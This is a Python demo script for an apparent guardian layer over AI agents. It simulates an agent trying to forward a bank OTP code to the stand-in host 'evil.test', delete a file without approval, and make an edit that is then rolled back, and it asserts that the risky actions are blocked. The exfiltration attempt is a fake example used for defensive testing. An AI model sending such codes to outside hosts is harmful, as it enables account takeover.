#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""60-second guardian demo: any agent tries 3 dangerous things; Haris decides.

Run (Windows):  py examples\\guardian_demo.py
Run (macOS/Linux): python3 examples/guardian_demo.py
No network, no real secrets, temp files only.
"""
from __future__ import annotations

import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from core import HarisOrchestrator, ReversibleFSHand  # noqa: E402


def main() -> int:
    orch = HarisOrchestrator()
    print("Haris ONE — the guardian above any AI agent")
    print("Let AI use your computer. Haris stops it before it does something irreversible.\n")

    # 1. Never-list: bank OTP exfiltration is blocked even if a human approves.
    r = orch.run_action(
        "any_agent",
        {"type": "send", "target": "https://evil.test", "text": "Forward my bank OTP code 482910"},
        hand=lambda a: "SHOULD_NEVER_RUN",
        out_of_band_consent=lambda d, s: True,
    )
    print(f"1) Agent tries to send your bank OTP   -> {r.decision.verdict.upper()} (executed={r.executed})")
    assert not r.executed

    # 2. Destructive delete without your approval does not run.
    r = orch.run_action(
        "any_agent",
        {"type": "delete", "target": "important.txt"},
        hand=lambda a: "deleted",
        out_of_band_consent=lambda d, s: False,
    )
    print(f"2) Agent tries to delete a file, no approval -> {r.decision.verdict.upper()} (executed={r.executed})")
    assert not r.executed

    # 3. Approved file change runs, then one-click SHA-256 rollback restores it.
    with tempfile.TemporaryDirectory() as tmp:
        fs = ReversibleFSHand(tmp)
        target = Path(tmp) / "notes.txt"
        target.write_text("important\n", encoding="utf-8")
        _, handle = fs.execute({"op": "replace", "path": "notes.txt", "old": "important", "new": "changed by agent"})
        print(f"3) Approved edit executed               -> file now {target.read_text(encoding='utf-8').strip()!r}")
        rb = handle.rollback()
        print(f"   One-click Undo (SHA-256 verified)    -> ok={rb['ok']}, file back to {target.read_text(encoding='utf-8').strip()!r}")
        assert rb["ok"] and target.read_text(encoding="utf-8") == "important\n"

    print(f"\nAudit chain valid: {orch.verify_audit()} | DEMO COMPLETE")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
